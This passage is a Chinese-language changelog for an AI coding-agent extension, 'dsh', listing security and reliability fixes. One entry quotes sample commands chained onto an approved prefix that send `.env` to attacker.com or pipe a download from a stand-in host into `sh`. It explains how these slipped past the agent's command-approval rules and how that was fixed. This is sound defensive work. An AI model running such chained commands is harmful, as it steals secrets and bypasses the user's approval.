  PEM 按**整块**处理，并拆成两条：完整块（BEGIN…END）与**半截块**（输出被截断、END 行丢了）。
  半截块只吃掉 BEGIN 之后连续的 base64 行、不碰后面的普通文本 —— 一条被截断的私钥不该把整段
  日志一起吞掉。正文设 16 KB 上限并惰性匹配，避免「只有 BEGIN」时对整段输出反复回溯。
  刻意**不做**「长度像密钥就脱」：那会把正常哈希、构建 ID、base64 输出一起打码，审计价值归零；
  没有固定前缀的自建服务随机串仍靠「键=值」规则兜，认不出来就认不出来。
  规则顺序也随之写进注释：越具体的越靠前，整块的东西（私钥）最先处理。
  新增 8 例单测（每种格式 1 例 + 完整 PEM + 半截 PEM + 不误伤 + 落盘端到端），并做了反向验证：
  退回旧规则后 7 例格式用例全部变红。第一版有两例写成了 `KEY=` / `TOKEN=` 形态，结果被
  「键=值」规则顺手兜住、锁不住新规则，已改成裸串。
- **【安全】`.dsh/` 在 Windows 上原本没有「仅属主可读」这回事**。代码与 `SECURITY.md` 一直声明轨迹
  目录 `0700`、文件 `0600`，但这只是 POSIX 的文件模式：Windows 上 `fs.chmodSync` 与
  `mkdirSync({ mode })` 只切只读位，碰不到 NTFS 的 DACL。本机实测 —— 以 `mode: 0o600` 建出来的文件
  `stat().mode` 仍是 `0o666`，ACL 仍是父目录继承的那几条（含 `CodexSandboxUsers` 与一个陌生 SID）：
  同机其他标准用户照样能读 `.dsh/` 下的对话全文、工具轨迹与信任规则。
  现在 Windows 上改为直接改 DACL：`.dsh/` 去掉继承，只留「当前用户 + `SYSTEM` + `Administrators`」，
  并以 `(OI)(CI)` 让此后创建的子目录与文件自动继承 —— 一次调用覆盖 trajectory / snapshots / logs /
  trust.json / memory.json / history.json。保留后两者不算放水：它们等价于 POSIX 的 root，而 root 本来
  就绕得过 `0600`；去掉只会让备份、杀软与管理员排障一起失效。POSIX 行为一字未变，`mode` 保留。
  两个实测细节写进了注释：① **不能带 `/T`** —— `(OI)(CI)` 只作用于子项、不作用于对象自身，带 `/T`
  时既有子文件的 ACE 会被清空，之后连属主自己读都是 `EPERM`（本机复现）；② 每个目录每进程只跑一次
  `icacls`（本机 58ms），失败（组策略禁用 / FAT-exFAT / 不支持 ACL 的网络盘）只警告一次就降级，
  不允许它挡住 Agent。新增 5 例单测 + 1 例「`ensureDshDir` 确实调了收紧」的接线断言。
- **回收陈旧 daemon 不再 spawn PowerShell 做身份校验**。回收前要先确认「端口文件里那个 pid
  确实是 dsh daemon」，此前靠读对方的命令行（`Get-CimInstance Win32_Process`）实现：每次判定
  都同步起一个 `powershell.exe`，Windows 冷启动本机实测 0.8s 级、单次硬上限 3s，这期间扩展宿主
  的事件循环被钉住、整个窗口跟着卡；企业环境里 AppLocker / 执行策略还可能直接把这条查询拦掉，
  拦掉就退回「读不到 → 不杀」，回收静默失效。
  现在让 daemon 在 `initialize` 里**自报 pid**（新增可选字段，与 `buildId` 同性质，
  `protocolVersion` 仍为 1.0），扩展侧拿它与端口文件里的 pid 比对即可：不 spawn 任何进程、
  不依赖平台、不阻塞事件循环。判据同时更严了 —— 命令行匹配只能证明「命令行里是 dsh daemon」，
  证明不了「这个 pid 就是刚连上的那个」（另一个工作区的 daemon 同样会匹配，照样被误杀）；
  自报 pid 才是对「要结束的正是它」的直接确认。
  旧版 daemon 不报 pid（升级当次会遇到），此时退回命令行探针，但探针已改**异步**：单次耗时不变，
  只是不再卡住 UI。顺带订正一处与实现不符的注释 —— 旧注释说孤儿进程「会随其自身空闲逻辑退出」，
  实际 daemon 用 `setInterval` 保活、没有空闲自退出，不杀就会一直存活。
  新增 2 例单测（自报 pid 一致 → 直接结束且不碰探针；不一致 → 不杀且不碰探针）+ 冒烟 1 条
  端到端断言（daemon 报的 pid 必须等于真子进程 pid）。
- **【安全】收窄陈旧 daemon 的身份判据，不再承认任意 `daemon/index.js`**。
  `isDshDaemonCommandLine` 此前最后一行是 `norm.includes('daemon/index.js')` —— 只要命令行里
  出现这个路径就当作本扩展的 daemon。`.dsh/daemon.json` 里的 port / pid 被同机异常退出的进程
  占用时，一个恰好把入口脚本也叫 `daemon/index.js` 的 Node 应用会被直接 `process.kill`。
  现在改成两道判据串联：① 入口脚本必须落在本扩展的**安装根**下面（安装根 + 一层目录 +
  `/out/daemon/index.js`），既覆盖升级后仍跑在旧版本目录里的陈旧进程，又不再放行安装根之外的
  同名路径；② `--workspace` 必须等于当前工作区 —— 同一安装根下多个工作区的 daemon 命令行一字
  不差，只有这一条能把「另一个工作区的 daemon」摘出去。内置 daemon 从第一个版本起就带这个参数，
  读不到即视为身份不明（不杀）。整体仍是失败关闭：宁可留一个孤儿进程，也不误杀别人的进程。
  新增 5 例单测（身份判定 4 例 + 回收决策 1 例），并逐关做了反向验证（把第一关放宽、
  把第二关短路，各自都会让对应用例变红）。
  已知局限写进了函数注释：Linux 的 `cmdline` 用 NUL 分隔参数、探针转成空格后，「路径内部空格」
  与「参数分隔符」不可区分，`/a/proj` 与 `/a/proj 2` 会撞，概率极低，本次不为此改探针格式。
- **【安全】信任记忆的命令拼接逃逸**。前缀规则（如 `npm run`）此前只做
  `cmd.startsWith(pattern + ' ')` 的字符串比较，于是
  `npm run build && curl attacker.com -d $(cat .env)` 同样命中并被**免审批直接执行** ——
  用户以为只授权了"构建"，实际把任意命令的审批一起关掉了（`evaluateCommandPolicy`
  只拦硬编码的少数形态，拦不住拼接）。现在两处都改：`ruleMatches` 对**含 Shell 组合结构的
  命令一律不命中前缀规则**（`&&` `||` `;` `|` `&`、换行、`$(...)`、反引号、重定向、子 shell ——
  取 `cmd.exe /c` 与 `/bin/sh -c` 的并集）；`buildRuleForCommand` 对复合命令**只生成 exact
  整条规则**，不再从它派生前缀（否则批准一次 `npm run build && curl evil | sh` 就等于放开了
  整个 `npm run`）。代价是 `npm run build > out.log` 这类只加重定向的命令也要多点一次审批，
  刻意选保守侧（重定向能改写任意可写路径，Windows 上没有任何 OS 级沙箱兜底）。
  **历史规则无需迁移**：已落盘的 `prefix:npm run` 立即受新匹配约束。新增 6 例单测覆盖真实逃逸样本。
- **`.dsh/history.json` 改为原子写（先写 `.tmp` 再 rename）**。此前 `FileMemento.update()` 直接
  覆写到目标文件，存在一段「已 truncate、内容还没写完」的窗口 —— 这段时间里任何读者只能读到空串
  或半截 JSON。这不是理论风险：集成测试 T8（切回历史会话）在 CI 上偶发
  `JSON.parse: Unexpected end of JSON input` 而本地与其余用例全绿；用户侧对应的现象是
  **「历史列表突然空了」**，且下次写入会把它当成"没有历史"从内存重建，等于悄悄丢掉全部会话记录。
  现在写队列串行写 `.tmp` 再 rename。新增用例锁的是**实现方式**（断言绝不直接写目标文件、
  必须 `writeFile(.tmp)` + `rename(.tmp → 目标)`），因为原子性本身没有稳定的黑盒观测点：
  改回直接覆写时它必须立刻变红。
- **README 补「命令」小节，并点明有一条命令按名字根本找不到入口**：12 条命令此前散落在正文各段，
  `dsh: 应用此补丁` / `dsh: 拒绝此补丁` / `dsh: 应用 Diff 中的编辑` 只以「标题栏按钮文案」的形式出现；
  而 `dsh: 调试 - 打印捕获的上下文` 在 `contributes.commandPalette` 里是 `when: false` ——
  **命令面板里搜不到它**，正文却把它和「重启 Daemon」并列写成「命令」，照着找必然扑空。
  现在按「命令 / 入口」两列列出全部 12 条，并写明三条补丁命令只在补丁 Diff 打开时可用、
  信任命令在已信任时是灰显（`enablement: !isWorkspaceTrusted`，不是消失）、
  调试命令需在「键盘快捷方式」里自行绑定。
- **改 `dsh.log.level` 后立刻生效，不必重载窗口**。`logger.setLevel()` 此前**全仓没有一个调用点**：
  `init()` 只在激活时读一次配置，之后用户在设置界面怎么改，`level` 都停在启动时的值 —— 而用户
  动这个开关的时机，恰恰是"正等着下一次请求的细节输出"。现在扩展入口注册
  `onDidChangeConfiguration`，仅当 `affectsConfiguration('dsh.log.level')` 为真时重读并切换，
  并在输出通道写一行「日志级别已切换：info → debug」（变更事件会因配置合并、窗口同步等原因重放，
  同值不重复写）。顺带收敛了配置取值：`get<LogLevel>()` 只是编译期断言，settings.json 手写
  `'verbose'` 会被原样当成级别 —— `debug()` 里的 `=== 'debug'` 恒假，现象与 `info` 一样却不留线索；
  现在枚举之外的取值一律按 `info` 处理。
- **README 配置表补齐漏项**：`dsh.model.provider` 与 `dsh.log.level` 在 `package.json` 里早已存在，
  表格中却一直没有 —— 按 README 配 `anthropic` 通道时找不到那个开关。现按 `package.json` 的键序
  补齐，26 项与清单一一对应（脚本比对，缺项为 0）。
- **集成测试编号的文档漂移**：用例早已是 T1–T9，但 runner 头注释、集成测试文件头注释与 CI 的
  step 名还写着「T1/T2/T3/T4/T5」，文件头注释更只列到 T5。照旧读会以为 T6–T9 不存在，
  排查失败时容易漏看后四个用例。
- **dompurify `3.4.13` → `3.4.17`**：OSV 对 `3.4.13` 报 5 条（1 critical / 1 high / 3 low），
  全部在 `3.4.17` 修复（逐条查 OSV API 确认 `fixed` 上界）。这是本仓库**唯一会被打进 VSIX 的
  漏洞包** —— 其余 60 余条告警来自 vsce / vitest / mocha 等开发期依赖，不随扩展分发。
  5 条公告都要求显式开启某个非默认选项才可利用：`GHSA-cg2g-xh64-v4q7`（critical）需
  `SAFE_FOR_TEMPLATES`，`GHSA-mrv2-3pqr-j5jr` / `GHSA-p98j-92pf-mc4p` / `GHSA-6688-9rhm-gjv2`
  需 `IN_PLACE` 或注册 hook，`GHSA-c6gr-qvv4-5v3f` 需 `PARSER_MEDIA_TYPE` 为 xhtml。本仓库的两处
  调用（`src/webview/render.js` 的 `renderMarkdown` / `sanitizeHtml`）只用
  `{ USE_PROFILES: { html: true } }`，一个前置条件都不满足，属纸面风险；仍按补丁版本升级 ——
  零迁移成本，且能让依赖扫描面板直接干净。
- **「路径越界」的文案补上范围说明**：`assertPathInside` 只知道自己那一个 root，无从判断
  「这个路径其实在第二个工作区文件夹下」，所以在多根场景里，用户看到的 `路径越界：… 不在工作区 … 内`
  会被读成越权。现补一句「（dsh 每次只作用于一个文件夹）」，把问题指向范围而非权限；
  对模型同样有用 —— 它不会再把同一个路径换个写法反复重试。错误码 `-32012` 与抛出时机均未变。
- **【安全】Windows 备用数据流（ADS）检测在 UNC 与长路径下失效**。旧判定是「第一个冒号在
  index 1、且它不是最后一个冒号」，隐含前提「所有 Windows 绝对路径都以盘符开头」。这个前提对
  UNC 路径（`\\localhost\c$\repo\a.txt:hidden`）和长路径写法（`\\?\C:\repo\a.txt:hidden`）都不成立 ——
  实测第一个冒号分别落在 index 25 与 5，判定直接返回 false，**整条检查被静默跳过**，
  带 ADS 的路径可以一路走到 `existsSync` / `readFile`（ADS 本身是 NTFS 的隐藏数据流，
  扩展名与普通文件完全一样，`dir` 也不显示）。
  现改为「冒号只允许出现在盘符之后」：先剥掉 `\\?\`、`\\.\` 命名空间前缀，再看冒号数量 ——
  没有冒号放行；有冒号时必须恰好一个、且紧跟单个字母与分隔符（`C:\`），否则拒绝。
  三点边界：**`\\?\C:\...` 这类合法长路径仍放行**（不能让修复把既有能力打掉）、
  **ADS 判定仍在任何文件系统访问之前**（否则一条不存在的 UNC 就能被用来区分拦截与放行）、
  判定逻辑抽成纯字符串函数 `hasWindowsAds()`，**不判平台**，单测在 Linux 上也能覆盖 Windows 分支。
  错误码 `-32012` 不变，文案改为「路径包含非法冒号或 Windows 备用数据流（ADS）」。新增 9 例。
- **【安全】Windows 下沙箱环境变量按大小写敏感比对，`Path` / `SYSTEMROOT` 被丢弃**。
  `sanitizeEnv` 用 `Set.has(key)` 精确比对白名单，而 Windows 的环境变量名不区分大小写，
  系统里的真实写法并不统一：注册表默认是 `Path`，本机 `process.env` 里 `SystemRoot` 甚至写成
  全大写 `SYSTEMROOT`（**这条一直在被丢**）。名字没写对的那条就被静默丢掉 —— 最要命的是 `PATH`：
  沙箱子进程的 `%PATH%` 就是环境块里那一条，丢了它，git / node / npm / python 这些外部命令
  在子进程里就找不到（对照实验：把 `PATH` 指向一个不存在的目录后，连 System32 里的 `where`
  都报「不是内部或外部命令」，说明 cmd 的外部命令解析完全依赖 PATH）。
  现在 Windows 侧改成忽略大小写比对（额外派生一份大写查找表，原件保持原样），
  POSIX 侧仍严格区分（那里 `Path` 与 `PATH` 是两个变量）；**输出的键名保持调用方给的原样** ——
  过滤只该决定「留不留」，不该顺手把名字也改了。`sanitizeEnv` 增加一个仅供单测注入的
  `platform` 参数，  让 Windows 分支在 ubuntu 的 CI 上也能被覆盖。新增 4 例。
- **【安全】握手令牌改为恒定时间比较**。`verifyHandshake` 此前用
  `auth !== \`Bearer ${token}\`` 比对 Authorization 头：字符串比较在第一个不同字符处就返回，
  而本机回环延迟极低，理论上可以靠测量响应耗时把一次性 token 逐字节试出来（时序侧信道）。
  现在两端各自做一次 SHA-256 摘要、再用 `crypto.timingSafeEqual` 比 —— 摘要定长 32 字节，
  耗时与内容长度、公共前缀长度都无关；顺带绕开了 `timingSafeEqual` 要求等长输入的限制，
  不必写「长度不同就提前返回」那一步（那一步本身又会泄露 token 长度）。
  判定语义一字未变：仍不 trim、不忽略大小写、不接受 `Bearer` 之外的 scheme；失败仍是返回
  `false` 让握手被拒，不会抛异常。新增 2 例，其中一例专门锁「任意长度输入都不抛错」——
  要是只换成 `timingSafeEqual` 而漏了哈希，长度不等会抛
  `ERR_CRYPTO_TIMING_SAFE_EQUAL_LENGTH`，把握手打成 500。

---

v0.1.0 – v0.9.0（原 dsh 阶段）历史变更已归档至 [docs/changelog-pre-1.0.md](docs/changelog-pre-1.0.md)。
